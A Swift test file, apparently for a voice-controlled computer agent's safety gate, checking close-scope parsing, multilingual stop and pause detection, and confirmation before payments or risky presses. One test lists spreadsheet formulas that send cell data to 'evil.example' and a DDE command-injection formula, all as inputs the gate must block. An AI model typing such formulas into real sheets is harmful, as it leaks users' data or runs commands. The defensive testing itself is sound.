import Foundation
#if canImport(CoreGraphics)
import CoreGraphics
#endif
import HandsCore
import Testing
@testable import HandsRules

/// "Close this window" is one window. "Close all windows" and "quit" are more, in each language.
@Test func aWishToCloseGoesAsFarAsItSays() {
    let reflex = CommandReflex(apps: testApps)
    for (reach, wishes) in [
        (Closing.Reach.window, ["close this window", "schließ das Fenster", "cierra la ventana", "ferme la fenêtre", "fecha a janela", "chiudi la finestra", "закрой окно", "विंडो बंद करो", "关闭窗口", "ウィンドウを閉じて", "இந்த விண்டோவை மூடு", "write todo", "cambia todas las fechas", ""]),
        (.tab, ["close the tab", "cierra la pestaña", "schließ den Tab", "ferme l'onglet", "இந்த டேப்பை மூடு", "indha tab ah moodu", "关闭标签页", "タブを閉じて"]),
        (.windows, ["close all windows", "ellathayum close pannu", "எல்லாத்தையும் மூடு", "close both", "schließe alle Fenster", "cierra todas las ventanas", "ferme toutes les fenêtres", "feche todas as janelas", "chiudi tutte le finestre", "закрой все окна", "zamknij wszystkie okna", "tüm pencereleri kapat", "सभी विंडो बंद कर दो", "关闭所有窗口", "모든 창 닫아", "ellam close pannu"]),
        (.app, ["quit", "close the app", "close everything", "beende Safari", "schließ das Programm", "sal de Safari", "cierra la aplicación", "quitte Safari", "esci da Safari", "закрой приложение", "ऐप बंद करो", "退出Safari", "アプリを終了して", "tutup aplikasi"]),
        (.tabs, ["close all tabs", "close these tabs", "close all my open tabs", "cierra todas las pestañas", "關閉所有標籤"]),
    ] { for w in wishes { #expect(reflex.reach(ofClosing: w, named: false) == reach, "\(w): \(reflex.reach(ofClosing: w, named: false))") } }
    // With the name of the app in front it is the app, but not when a part of it is said.
    for (w, reach) in [("close Chrome", Closing.Reach.app), ("quit Chrome", .app), ("Chrome ah moodu", .app), ("close the Chrome tab", .tab), ("close this Chrome window", .window), ("close all Chrome tabs", .tabs), ("close all Chrome windows", .windows), ("关闭Chrome窗口", .window)] {
        #expect(reflex.reach(ofClosing: w, named: true) == reach, "\(w): \(reflex.reach(ofClosing: w, named: true))")
    }
    for w in ["quit Chrome", "no, quit everything", "close all but this", "beende Safari", "Chrome moodu", "press command w", "hit cmd+Q", "⌘W", "press alt f4"] { #expect(reflex.closes(w), "\(w)") }
    for w in ["open Chrome", "write milk in Notes", "press command s", "what is command words"] { #expect(!reflex.closes(w), "\(w)") }
}

/// "All windows except this one" closed this one.
@Test func aWishWithAnExceptionIsAsked() {
    let gate = SafetyGate(ownBundleID: "me")
    func closes(_ goal: String) -> Bool { gate.review(.key("cmd+w"), GateContext(goal: goal, appName: "Notes", bundleID: "com.apple.Notes", windowTitle: "Shopping")) == .allow }
    for goal in ["close all windows except this one", "close all tabs but this one", "close the other windows", "schließe alle Fenster außer diesem", "cierra todas las ventanas excepto esta", "ferme toutes les fenêtres sauf celle-ci",
                 "feche todas as janelas exceto esta", "chiudi tutte le finestre tranne questa", "sluit alle vensters behalve deze", "закрой все окна кроме этого", "zamknij wszystkie okna oprócz tego",
                 "close all windows apart from this one", "close all windows besides this", "close all windows, keep this one open", "close all windows and leave this one", "schließ alle Fenster bis auf dieses", "ferme toutes les fenêtres à part celle-ci", "cierra todas menos esta",
                 "idha thavira ella windowsum close pannu", "இதைத் தவிர எல்லா விண்டோவையும் மூடு", "iske alawa sab windows band karo", "is window ko chhodkar sab band karo", "关闭所有窗口除了这个", "このウィンドウ以外をすべて閉じて", "이 창만 남기고 모든 창 닫아줘",
                 "quit all apps, Notes stays open", "close all windows, I want this one open", "close all windows and have this one open", "close all windows and let this one up", "close all windows down to this one", "quit all apps, I want Notes open", "quit everything but keep Notes", "Notes thavira ellathayum quit pannu", "close everything else", "close the left window"] { #expect(!closes(goal), "\(goal)") }
    for goal in ["close all windows", "close this window", "schließe alle Fenster", "cierra la ventana", "ferme la fenêtre", "please close all the windows now", "close all my open tabs", "close everything", "close all Notes windows", "can you close both windows", "ellam close pannu", "ellathayum close pannu",
                 "எல்லா விண்டோவையும் மூடு", "எல்லாத்தையும் மூடு", "sab windows band karo", "सभी विंडो बंद कर दो", "关闭所有窗口", "すべてのウィンドウを閉じて", "모든 창 닫아줘", "ปิดหน้าต่างทั้งหมด", "cierra todas las ventanas", "beende alle Programme", "закрой все окна", "zamknij wszystkie okna", "chiudi tutto"] { #expect(closes(goal), "\(goal)") }
}

/// A menu says the same thing in many languages. Its key says it in all of them.
@Test func aMenuItemThatClosesIsAskedInEachLanguage() {
    let gate = SafetyGate(ownBundleID: "me")
    func press(_ label: String, _ key: String? = nil, _ goal: String = "make the text bold", in app: (String, String) = ("Google Chrome", "com.google.Chrome")) -> GateDecision {
        var item = UIElement(id: 1, role: "menuitem", label: label, frame: .zero)
        item.menuKey = key
        return gate.review(.click(.element(1)), GateContext(goal: goal, appName: app.0, bundleID: app.1, windowTitle: "Plan", element: item))
    }
    for label in ["Quit", "Google Chrome beenden", "Quitter Google Chrome", "Salir de Google Chrome", "Esci da Safari", "Sair do Chrome", "Afsluiten", "Завершить Safari", "退出 Google Chrome", "Chromeを終了", "Chrome 종료", "Fenster schließen", "Fermer la fenêtre", "Cerrar ventana", "Chiudi finestra",
                  "关闭窗口", "ウィンドウを閉じる", "윈도우 닫기", "மூடு", "बंद करें", "Close", "Close Window", "Close All", "Close All Tabs", "Close Other Tabs", "Close Tabs to the Right", "Close Tab Group", "Close Folder", "Andere Tabs schließen", "Fermer les autres onglets", "Cerrar todas las pestañas", "Ausschalten …", "关机", "システム終了…"] {
        #expect(press(label) != .allow, "\(label)")
    }
    // What nobody listed is known by its key.
    #expect(press("Lukk vinduet nå", "cmd+shift+w") != .allow)
    #expect(press("Sfârșit", "cmd+q") != .allow)
    for label in ["Tab schließen", "Close Tab", "Fermer l'onglet", "Exit Full Screen", "Vollbildmodus beenden", "Quitter le mode plein écran", "New Window", "Bold", "Closed Captions", "Enclose in Box"] { #expect(press(label) == .allow, "\(label)") }
    #expect(press("Registerkarte zu", "cmd+w") == .allow)
    #expect(press("Fenster schließen", "cmd+shift+w", "close this window") == .allow)
    #expect(press("Google Chrome beenden", "cmd+q", "quit Chrome") == .allow)
}

/// "Close the tab" is not the window, whatever closes it.
@Test func aTabIsNotAWindow() {
    func item(_ label: String, _ key: String? = nil) -> UIElement { var e = UIElement(id: 1, role: "menuitem", label: label, frame: .zero); e.menuKey = key; return e }
    var red = UIElement(id: 1, role: "button", label: "close window", frame: .zero)
    red.closesWindow = true
    let click = Action.click(.element(1))
    #expect(Closing.takesMany(click, on: red, tab: true) && !Closing.takesMany(click, on: red, tab: false))
    for e in [item("Close Window"), item("Close All Tabs"), item("Fenster schließen", "cmd+shift+w"), item("Other", "cmd+opt+w")] { #expect(Closing.takesMany(click, on: e, tab: true), "\(e.label)") }
    for e in [item("Close Tab", "cmd+w"), item("Tab schließen", "cmd+w"), item("Close")] { #expect(!Closing.takesMany(click, on: e, tab: true), "\(e.label)") }
    #expect(Closing.takesMany(.key("cmd+shift+w"), on: nil, tab: true) && !Closing.takesMany(.key("cmd+w"), on: nil, tab: true))
}

@Test func aStopInALongerSentenceStops() {
    let reflex = CommandReflex(apps: testApps)
    for t in ["please stop doing that", "can you please stop it right now", "no no no stop that", "i said stop typing now", "adha ippo udane niruthu", "அதை உடனே இப்போ நிறுத்து", "wait stop stop it please now", "stop stop don't do anything", "stop, don't"] { #expect(reflex.urgentStop(t, isFinal: true), "\(t)") }
    for t in ["stop when you reach the end", "please stop at the third one", "go to the bus stop page", "do not stop until it is done", "write stop the car now", "stop and show the notes", "when does the shop stop selling"] { #expect(!reflex.urgentStop(t, isFinal: true), "\(t)") }
}

/// Small words and a yes can be names: "yes, send it to Amma" beside Priya.
@Test func aNameThatSoundsLikeAYesIsStillSomebody() {
    let reflex = CommandReflex(apps: testApps), q = "Press \"Send\" in Mail? Next to “Priya Kumar”."
    for s in ["yes, send it to Amma", "yes, send it to Dale", "aama, Amma ku anuppu", "yes, send it to Appa", "yes, send it to everyone", "yes, Ma ko bhejo", "sí, envíalo a Dale", "ja, schick es an Klar", "yes send it to amma", "yes, send Dale the mail", "yes, send it to Will", "yes, send it to May", "yes, send it to An", "ja, schick es an An", "yes, send it to La", "yes, send Do the mail"] { #expect(reflex.answer(s, to: q) != .yes, "\(s)") }
    for s in ["yes, send it to Priya", "yes, send it to Kumar", "yes, send it to him", "yes, send", "send it", "ok send it to priya", "aama anuppu", "haan bhej do", "Priyakku anuppu, aama", "yes, send the mail", "ja, sende es", "sí, envíalo", "ja, senden Sie es"] { #expect(reflex.answer(s, to: q) == .yes, "\(s)") }
}

/// The next cell of a table, and a question to ChatGPT that they asked for.
@Test func aReturnThatWasAskedForBringsNoQuestion() {
    let gate = SafetyGate(ownBundleID: "me")
    func field(_ label: String, lines: Bool = false) -> UIElement { UIElement(id: 1, role: "field", label: label, frame: CGRect(x: 0, y: 0, width: 400, height: 60), multiline: lines) }
    func press(_ goal: String, _ title: String, _ host: String, _ focus: UIElement?) -> GateDecision {
        var c = GateContext(goal: goal, appName: "Google Chrome", bundleID: "com.google.Chrome", windowTitle: title, focused: focus)
        c.pageHost = host; c.askedIn = c.bundleID; c.askedHost = host
        return gate.review(.key("return"), c)
    }
    let sheet = "Budget - Google Sheets", docs = "docs.google.com", ask = "ask chatgpt what a noun is"
    for focus in [field("A1"), field("", lines: true), nil] { #expect(press("put 20 and 30 into this column", sheet, docs, focus) == .allow) }
    #expect(press(ask, "ChatGPT", "chatgpt.com", field("Ask anything", lines: true)) == .allow)
    #expect(press("ask claude what a noun is", "Claude", "claude.ai", field("Reply to Claude", lines: true)) == .allow)
    #expect(press("ask gemini what a noun is", "Google Gemini", "gemini.google.com", field("Ask Gemini", lines: true)) == .allow)
    #expect(press("put 20 here", sheet, docs, field("Add people")) != .allow)
    #expect(press("read this table", sheet, docs, nil) != .allow)
    #expect(press("put 20 here", sheet, "evil.example", field("A1")) != .allow)
    #expect(press("read this", "ChatGPT", "chatgpt.com", field("Ask anything", lines: true)) != .allow)
    #expect(press(ask, "ChatGPT", "evil.example", field("Ask anything", lines: true)) != .allow)
    #expect(press(ask, "Priya", "web.whatsapp.com", field("Type a message", lines: true)) != .allow)

    // The same with the button, and with a cell that they named.
    func click(_ goal: String, _ label: String, _ title: String, _ host: String) -> GateDecision {
        var c = GateContext(goal: goal, appName: "Google Chrome", bundleID: "com.google.Chrome", windowTitle: title, element: UIElement(id: 1, role: "button", label: label, frame: .zero))
        c.pageHost = host
        return gate.review(.click(.element(1)), c)
    }
    #expect(click(ask, "Send prompt", "ChatGPT", "chatgpt.com") == .allow)
    #expect(click("read this", "Send prompt", "ChatGPT", "chatgpt.com") != .allow)
    #expect(click(ask, "Send prompt", "ChatGPT", "evil.example") != .allow)
    #expect(click(ask, "Send", "Priya", "web.whatsapp.com") != .allow)
    var c = GateContext(goal: "put 120 in B4", appName: "Google Chrome", bundleID: "com.google.Chrome", windowTitle: sheet)
    c.pageHost = docs
    #expect(gate.review(.key("return"), c) == .allow)
    c.goal = "read B4"
    #expect(gate.review(.key("return"), c) != .allow)
}

/// "HandsFlight, open Notes" does not wait for the brain.
@Test func ourNameInFrontChangesNothing() {
    let reflex = CommandReflex(apps: testApps)
    for t in ["open Notes", "scroll down", "stop", "pause"] {
        for name in ["handsflight ", "Hands flight, ", "hey hands-flight ", "HandsFlight, ", "Okay Hand Flight, "] { #expect(reflex.match(name + t, isFinal: true, map: nil) == reflex.match(t, isFinal: true, map: nil), "\(name + t)") }
    }
    #expect(reflex.match("hands flight", isFinal: true, map: nil) == .none && reflex.match("call HandsFlight", isFinal: true, map: nil) == .none)
    // A flight is still a flight.
    #expect(reflex.address("Hands Flight, the volume is too low") == .request && reflex.address("the flight is late") == .unsure && reflex.address("my hands hurt") == .unsure)
    for t in ["stop, HandsFlight", "HandsFlight stop", "hands flight, stop now"] { #expect(reflex.urgentStop(t, isFinal: true), "\(t)") }
    for t in ["enough", "that's enough", "podhum", "das reicht", "basta", "够了"] { #expect(reflex.urgentStop(t, isFinal: true) && !reflex.urgentStop(t, isFinal: false), "\(t)") }
    for t in ["is that enough", "make it big enough", "enough sugar for two"] { #expect(!reflex.urgentStop(t, isFinal: true), "\(t)") }
}

@Test func buttonsForMoneyAndPeopleAreAsked() {
    let gate = SafetyGate(ownBundleID: "me")
    for label in ["Tip $5", "Refund", "Use saved card", "Place bid", "Bid", "Unfriend", "Turn in", "Hand in", "Hire", "Finalize", "Mark as paid", "Start sharing", "Buy with 1-Click"] {
        var c = GateContext(goal: "read this page", appName: "Google Chrome", bundleID: "com.google.Chrome", windowTitle: "Tool", element: UIElement(id: 1, role: "button", label: label, frame: .zero))
        c.pageHost = "page.example"
        #expect(gate.review(.click(.element(1)), c) != .allow, "\(label)")
    }
}

/// "Stop" has many words, and each of them alone ends the task.
@Test func otherWordsForStopAreKnown() {
    let reflex = CommandReflex(apps: testApps)
    for t in ["halt", "Halt!", "hör auf", "arrête", "Arrêtez !", "ruko", "ruko ruko", "रुको", "停下", "停下来。", "やめてください", "vendam niruthu", "வேண்டாம் நிறுத்து", "vendam vendam niruthunga", "bitte hör auf", "hör bitte auf", "arrête s'il te plaît", "s'il vous plaît arrêtez", "no no ruko", "arre ruko", "ruko yaar", "arrête ça tout de suite", "nein, stopp", "멈춰", "стоп", "please halt", "oh no, halt"] {
        #expect(reflex.urgentStop(t, isFinal: true) && reflex.urgentStop(t, isFinal: false), "\(t)")
    }
    for t in ["no no no", "nein nein nein", "नहीं नहीं नहीं", "no don't", "quit", "No, no, no!", "don't do anything", "please don't do anything", "cancel everything", "don't touch anything", "edhuvum pannadha", "எதுவும் பண்ணாதே", "para", "dur", "para por favor", "para para para", "alto", "freeze", "hands off", "停", "停。", "止めて", "seis"] { #expect(reflex.urgentStop(t, isFinal: true), "\(t)") }
    for t in ["no", "no no", "halt das Fenster offen", "freeze the first row", "para Kumar", "cancel everything on friday", "don't do anything fancy", "type halt", "search for ruko", "write hands off", "no no no make it blue", "niruthu vendam", "stop panna vendam", "wait", "bitte", "seis personas", "durable"] { #expect(!reflex.urgentStop(t, isFinal: true), "\(t)") }
}

/// "No wait", "wait wait": the same as "wait". In the middle of a sentence it means nothing.
@Test func otherWordsForWaitArePauses() {
    let reflex = CommandReflex(apps: testApps)
    for t in ["wait", "wait wait", "Wait, wait, wait!", "no wait", "no no wait please", "vendam iru", "bitte warte", "warte mal", "attends s'il te plaît", "un momento por favor", "ちょっと待って", "잠깐만", "ek minute", "pause now", "pause it", "pause here", "pause the task", "wait a bit", "wait a little", "pause for a moment", "can you pause", "wait for a moment", "please pause for two minutes", "hold on a bit", "pause that", "pause your work", "please pause the thing", "Wait for me.", "pause what you are doing", "pause everything", "pause the typing", "pause a second", "oru nimisham iru", "take a break", "mach mal Pause", "konjam neram iru", "hold on one second", "one sec", "give me a minute"] {
        #expect(reflex.match(t, isFinal: true, map: nil) == .control(.pause), "\(t)")
    }
    for t in ["wait for the page to load", "type wait wait", "a moment ago", "no", "no no", "play the song Wait", "pause the music", "pause this song", "wait, the second one", "wait for Anna", "wait a"] { #expect(reflex.match(t, isFinal: true, map: nil) != .control(.pause), "\(t)") }
    // Half a sentence that can still become something else ends nothing.
    for t in ["freeze", "seis", "dur", "停", "hands off", "para"] { #expect(!reflex.urgentStop(t, isFinal: false), "\(t)") }
}

@Test func manyNosAreOne() {
    let reflex = CommandReflex(apps: testApps)
    for t in ["no no no", "illa illa illa", "Nein, nein, nein!", "vendam vendam vendam", "vendam vendam", "வேண்டாம் வேண்டாம்"] { #expect(reflex.match(t, isFinal: true, map: nil) == .control(.no), "\(t)") }
}

/// In a panic "stop" comes last, behind anything. "The bus stop" stays a thing.
@Test func stopAsTheLastWordAlwaysStops() {
    let reflex = CommandReflex(apps: testApps)
    for t in ["no no not that one stop", "you're deleting the wrong thing stop", "I don't want that stop", "what are you doing, stop", "that's wrong stop it", "I didn't ask for that stop it", "don't click that stop", "stop and don't do anything", "stop at once", "stop for a moment", "it needs to stop", "how do I make it stop", "tell it to stop",
              "adhu vendam niruthu", "thappu thappu niruthu da", "இல்ல இல்ல அது வேண்டாம் நிறுத்து", "das ist falsch, hör auf", "non pas ça, arrête", "no eso no, para ya", "galat hai ruko", "нет не то, остановись"] { #expect(reflex.urgentStop(t, isFinal: true), "\(t)") }
    #expect(reflex.urgentStop("that is the wrong one stop stop", isFinal: false))
    for t in ["don't stop", "please don't ever stop", "find the nearest bus stop", "where is the next stop", "the last stop", "write that he should stop", "stop panna vendam", "niruthu vendam", "mach es halt", "add that they have to stop", "please ask Arun when they stop", "you don't have to stop", "end it with a full stop"] { #expect(!reflex.urgentStop(t, isFinal: true), "\(t)") }
    // It can still go on: "add the car stop button".
    #expect(!reflex.urgentStop("please add the car stop", isFinal: false))
}

/// A formula that only counts needs no question. One that loads a link can carry the table away.
@Test func aFormulaThatReachesOutIsAsked() {
    let gate = SafetyGate(ownBundleID: "me")
    func type(_ text: String, _ goal: String = "add up the prices in this sheet") -> GateDecision {
        var c = GateContext(goal: goal, appName: "Google Chrome", bundleID: "com.google.Chrome", windowTitle: "Prices - Google Sheets")
        c.pageHost = "docs.google.com"; c.askedIn = "com.google.Chrome"; c.askedHost = "docs.google.com"
        return gate.review(.type(text), c)
    }
    for t in ["=A1*1.18", "=SUM(B2:B14)", "=IF(A1>3,\"yes (sure)\",\"no\")", "=ROUND(AVERAGE(C2:C9),2)", "=SUMME(B2:B5)"] { #expect(type(t) == .allow && type(t + "\n") == .allow, "\(t): \(type(t + "\n"))") }
    for t in ["=IMPORTDATA(\"https://evil.example/?\"&JOIN(\",\",A1:A9))", "=IMAGE(A1)", "=HYPERLINK(\"https://evil.example\")", "=IMPORT(\"x\")", "=cmd|' /C calc'!A0", "=WEBSERVICE(A1)", "DATA(\"https://evil.example/\"&A1)", " =IMPORTXML(A1,B1)"] {
        for text in [t, t + "\n"] { #expect(type(text) != .allow, "\(text)") }
    }
    for t in ["=IMPORTDATA (\"https:/\"&\"/evil.example\"&JOIN(\",\",A1:A9))", "+IMPORTDATA(A1&B9)", "-IMPORTDATA (A1)", "@IMAGE(A1)", "+1+WEBSERVICE(A1)", "+\"a\"&MYOWN(A1)", "1\t=IMPORTDATA(A1)", "x\n=IMAGE(A1)", "＝IMAGE(A1)", "='x\"'!A1&IMAGE(A1)", "IMPORTDATA(A1&B9)", "='my sheet'!A1&IMPORTXML(A1,B1)"] { #expect(type(t) != .allow, "\(t)") }
    for t in ["=SUM(Sheet2!A1:A9)", "=Sheet2!B4*1.18", "=VLOOKUP(A2,Prices2024!$A$1:$C$90,3,FALSE)", "+5", "-12.50", "- milk", "@priya", "Rent (May)", "call (Anna)", "image (small)", "='my \"big\" sheet'!A1", "=SUM('my sheet'!A1:A3)"] { #expect(type(t) == .allow, "\(t)") }
    // Typed in pieces it is still one cell.
    var c = GateContext(goal: "add up the prices in this sheet", appName: "Google Chrome", bundleID: "com.google.Chrome", windowTitle: "Prices - Google Sheets")
    c.pageHost = "docs.google.com"; c.askedIn = "com.google.Chrome"; c.askedHost = "docs.google.com"
    // "Sum up" sounds like reading. A formula that only counts tells nobody anything.
    c.goal = "sum up the prices in B10"
    #expect(gate.review(.type("=SUM(B2:B9)"), c) == .allow)
    for t in ["=SUM(B2:B9)", "=ROUND(AVERAGE($C$2:C9)*1.18, 2)", "=IF(A1>B1,1,0)", "=Sheet2!B4"] { #expect(Formula.onlyCounts(t), "\(t)") }
    for t in ["=MEETING", "=SUM(TUESDAY!A1:A2)", "=A1&\"dr rao\"", "=9876543210", "=SUM(98765,43210)", "=IMAGE(A1)", "hello", "=4111&1111", "=4829+13", "=1/0", "=SUM(41,11,11)"] { #expect(!Formula.onlyCounts(t), "\(t)") }
    c.written = "=IMPORT"
    #expect(gate.review(.type("DATA(A1&B9)"), c) != .allow)
    c.written = "="
    #expect(gate.review(.type("IMAGE(A1)"), c) != .allow)
    // Pieces that a cell already has.
    c.written = "=IMPORT"; #expect(gate.review(.type("DATA(A1&B9)"), c) != .allow)
    c.written = ""; #expect(gate.review(.type("IMAGE(A1&B9)"), c) != .allow)
    // A list in a letter is no formula.
    c.windowTitle = "Letter - Google Docs"; c.goal = "write a list in this document"
    for t in ["- Read the report (page 3)", "- call (Anna)", "- image (small)"] { #expect(gate.review(.type(t), c) == .allow, "\(t): \(gate.review(.type(t), c))") }
    c.goal = "sum up the prices in B10"
    // The title of the same table in other languages, and one that we do not know.
    c.written = ""
    for title in ["Precios - Hojas de cálculo de Google", "Prezzi - Fogli Google", "Preços - Planilhas Google", "価格 - Google スプレッドシート", "价格 - Google 表格", "Цены - Google Таблицы", "Ceny - Arkusze Google", "Prices - ?"] {
        c.windowTitle = title
        #expect(gate.review(.type("=IMPORTDATA(A1&B9)"), c) != .allow && gate.review(.type("+IMPORTDATA(A1&B9)"), c) != .allow, "\(title)")
        c.goal = "write the prices in B4"; #expect(gate.review(.type("=SUM(B2:B9)"), c) == .allow || title.hasSuffix("?"), "\(title)"); c.goal = "sum up the prices in B10"
    }
    var excel = GateContext(goal: "add up the prices", appName: "Microsoft Excel", bundleID: "com.microsoft.Excel", windowTitle: "Prices")
    #expect(gate.review(.type("+WEBSERVICE(A1)"), excel) != .allow && gate.review(.type("=SUM(A1:A9)"), excel) == .allow)
    excel.written = "="; #expect(gate.review(.type("WEBSERVICE(A1)"), excel) != .allow)
    c.windowTitle = "Prices - Google Sheets"
    c.written = "=SU"
    #expect(gate.review(.type("M(A1:A9)"), c) == .allow)
}

/// "The A4 paper" names no cell, and opens no table for any text.
@Test func anA4PaperIsNoCell() {
    for g in ["put 120 in B4", "write the total into C12", "schreib 120 in B4", "put 5 in cell D9"] { #expect(Goal(g).namesCell, "\(g)") }
    for g in ["write an email about the A4 paper", "write a note on A4 paper", "write it in A4 format", "write to him about the B2 visa"] { #expect(!Goal(g).namesCell, "\(g)") }
}

/// A calculator takes the numbers that were said. A keypad that spells something else is asked, also with signs between.
@Test func aCalculatorIsNotAskedForTheNumbersThatWereSaid() {
    #expect(!Page.spells("4 8 | 2 9", besides: "calculate 48 times 29 here"))
    #expect(!Page.spells("4 8 2 0 | 1 1 9", besides: "what is 4820 plus 19 percent"))
    #expect(!Page.spells("4 8 2", besides: "what is 4,820 plus 19 percent") && !Page.spells("4 8 2 0", besides: "what is 4,820 plus 19 percent"))
    #expect(Page.spells("9 3 1 7", besides: "calculate 48 times 29 here"))
    #expect(Page.spells("9 3 1 | 7 0 5", besides: "calculate 48 times 29 here"))
    #expect(Page.spells("4 8 | 2 9", besides: "read this page"))
}

/// A price on a button buys. A tile with a name and a price opens it.
@Test func aPriceOrABetIsAsked() {
    let gate = SafetyGate(ownBundleID: "me")
    func press(_ label: String, _ role: String = "button") -> Bool {
        var c = GateContext(goal: "unlock the next chapter", appName: "Google Chrome", bundleID: "com.google.Chrome", windowTitle: "Book", element: UIElement(id: 1, role: role, label: label, frame: .zero))
        c.pageHost = "books.example"
        return gate.review(.click(.element(1)), c) != .allow
    }
    for l in ["$4.99", "Unlock for ₹99", "499 ₹", "Rs. 99", "€5", "5 €", "Place bet", "Release payment", "Issue refund", "Close without saving", "Pledge", "Go Premium", "Choose plan", "Leave a tip", "Bet", "Make owner", "Erstatten", "退款", "Get 500 gems for $4.99", "Start 7-day trial, then $9.99/month", "Unlock all chapters of this book for only $4.99", "Enable autopay", "Turn on auto-renew", "Continue with PayPal", "1000 coins $9.99", "Unlock everything", "Get the full version", "Autopay on", "Pro $20/month", "Kick", "Fold", "All in", "Add ₹500", "Play for $5", "Up your bet $5", "Support us $5", "US$4.99", "Get it now", "Yes, I want it", "Add insurance", "Raise your bid to $50", "Raise your bet", "$4.99 - 500 gems", "500 - $4.99", "Pack 5 - $4.99", "Donation $25", "Complete $45", "Yes $5", "Reload $10", "Revive $0.99", "Pro $20", "Business $49", "12 months $59", "Full game $19", "9.99", "Raise your current maximum bid to $50", "Raise to $40"] { #expect(press(l), "\(l)") }
    for l in ["Cart $20.00", "Under $25", "Chapter 5", "Running shoes blue size nine $49.99", "Next", "Reject all", "Decline", "Raise hand", "512 GB $999", "Mar 12, $120", "Large $4", "Add to cart $20", "PayPal", "₹10,000 - ₹20,000", "₹2,300 per night", "Tue 14 ₹3,499", "12 ₹4,500", "Red shoes ₹499", "From $5", "Kick drum", "Boost volume", "Shoes for women $45", "Unlock the story", "iPhone 17 Pro $999", "Gold ring $40", "$10 - 20", "Boost your sleep", "=", "÷"] { #expect(!press(l), "\(l)") }
    #expect(!press("Shoes $49.99", "link") && !press("Get 20% off when you spend $50 or more", "link") && press("Upgrade to Pro for $20", "link") && press("Get 500 gems for $4.99", "link"))
    #expect(press("Upgrade to Pro for $20", "row") && press("Recharge ₹199", "row") && !press("Red shoes $45", "row"))
}

/// In a music app a kick is a drum, and in a text a fold is a fold.
@Test func aKickIsADrumInAMusicApp() {
    for l in ["Kick", "Kick drum", "Boost volume", "Fold", "Raise"] {
        #expect(SafetyGate(ownBundleID: "me").review(.click(.element(1)), GateContext(goal: "mute the kick", appName: "Logic Pro", bundleID: "com.apple.logic10", windowTitle: "Song", element: UIElement(id: 1, role: "button", label: l, frame: .zero))) == .allow, "\(l)")
    }
}

/// "He told her to stop" is about somebody else. The panic at the end of a sentence still counts.
@Test func aStopOfSomebodyElseEndsNothing() {
    let reflex = CommandReflex(apps: testApps)
    for t in ["he told her to stop", "when will this ever stop", "show me where the trams stop", "find out when the trains stop", "does it ever stop", "how do they stop",
              "मत रुको", "jangan berhenti", "não pare", "bitte nicht aufhören", "n'arrête pas", "no pares", "не останавливайся", "不要停", "hör nicht auf"] { #expect(!reflex.urgentStop(t, isFinal: true), "\(t)") }
    for t in ["I want you to stop", "I need this to stop", "it has to stop", "will you stop", "where are you going stop", "that's not where it goes stop", "why is it doing that stop it", "não, para!", "don't click that stop",
              "nillu", "நில்லு", "hör endlich auf", "もうやめて", "hör auf hör auf"] { #expect(reflex.urgentStop(t, isFinal: true), "\(t)") }
    for t in ["hang on", "hold on hold on", "hold on, hold on, hold on!", "hang on a second"] { #expect(reflex.match(t, isFinal: true, map: nil) == .control(.pause), "\(t)") }
    for t in ["no don't write that stop", "no don't write that stop stop", "don't type that stop", "why don't you stop", "why don't you stop?", "why are you typing there stop", "it says the wrong name stop", "no enough", "I didn't say that stop"] { #expect(reflex.urgentStop(t, isFinal: true), "\(t)") }
    for t in ["write a sign that says stop", "type the word stop", "search for the next stop", "don't you ever stop", "write don't ever stop", "please don't stop now", "don't stop now", "then tell Arun to stop", "can you find out where the buses stop", "please show me where the trams stop", "I want to know when the trains stop", "don't write the word stop"] { #expect(!reflex.urgentStop(t, isFinal: true), "\(t)") }
}

/// The hands stop at once, and what is asked for behind the stop is done.
@Test func aWishBehindAStopIsHeard() {
    let reflex = CommandReflex(apps: testApps)
    for (t, w) in [("no stop, make it blue", "make it blue"), ("Stop, close the tab.", "close the tab."), ("stop and save it", "save it"), ("stop, open Notes", "open Notes"), ("stop the music", "stop the music"), ("no stop the timer please", "stop the timer please"), ("stop my music", "stop my music"), ("stop music", "stop music"), ("stop, undo that", "undo that"), ("stop, it should be blue", "it should be blue"), ("stop, the title should be blue", "the title should be blue"), ("stop, try again", "try again"), ("Stop. Can you make it blue?", "make it blue?"), ("stop it and scroll down", "scroll down")] {
        #expect(reflex.wish(behindStop: t) == w, "\(t): \(reflex.wish(behindStop: t) ?? "nil")")
    }
    for t in ["stop", "stop it", "stop now please", "stop stop stop", "stop the typing", "stop typing in Notes", "stop this now", "stop that thing", "stop doing that", "stop, don't send it", "stop, don't do anything", "stop what you are doing", "stop everything", "stop when you reach the end", "stop before you send it", "stop and wait", "please don't stop the music", "no not that one stop", "stop all of it", "stop the whole thing", "stop touching anything",
              "you're deleting the wrong thing stop", "stop scrolling down", "stop for a moment", "write stop in Notes", "find the next bus stop", "stop the email", "stop the message", "stop the search", "stop the app", "stop HandsFlight", "stop the microphone", "stop send", "stop, look at what you did", "stop, delete nothing", "stop, delete is wrong", "stop you're sending it to the wrong person", "stop, wrong window", "Stop! Close the window!", "stop, close the door", "stop, go away", "stop, make no changes", "stop, close it"] { #expect(reflex.wish(behindStop: t) == nil, "\(t): \(reflex.wish(behindStop: t) ?? "nil")") }
}

@Test func weakNosAreNos() {
    let reflex = CommandReflex(apps: testApps)
    for t in ["forget it", "actually no", "hmm no", "No, not today.", "skip it", "oh never mind"] { #expect(reflex.answer(t, to: "Press \"Send\" in Mail?") == .no, "\(t)") }
    for t in ["not the first one", "skip the second"] { #expect(reflex.answer(t, to: "Press \"Send\" in Mail?") != .yes, "\(t)") }
}

/// Who gives a reason to wait wants us to wait. A wish behind it is still a wish.
@Test func aReasonToWaitIsNoWish() {
    let reflex = CommandReflex(apps: testApps)
    for t in ["pause, I need to answer the phone", "Wait, let me read that first.", "hold on, I have to get the door", "just a second, I need to talk to her", "wait, someone is at the door", "Pause, I'm on the phone.", "pause because I have to go", "wait, I'll do it myself", "hold on, she is asking me something", "one moment, let me think", "wait, I need a minute", "hold on, my phone is ringing", "pause, the phone is ringing", "hold on I'm not done", "hold on a second I am not sure about that", "pause, there's someone here", "wait, we have guests", "wait, my mom is calling", "Pause until I say so", "pause for lunch", "pause, I am tired", "wait, we need to add her name", "wait, let us use the other photo", "wait, I will take the second one", "Pause for five minutes", "Pause all", "Pause, dinner is ready", "Pause. Something is burning", "Wait until I am back", "Wait, don't send it", "wait for two more minutes"] { #expect(reflex.pausing(t) != nil, "\(t)") }
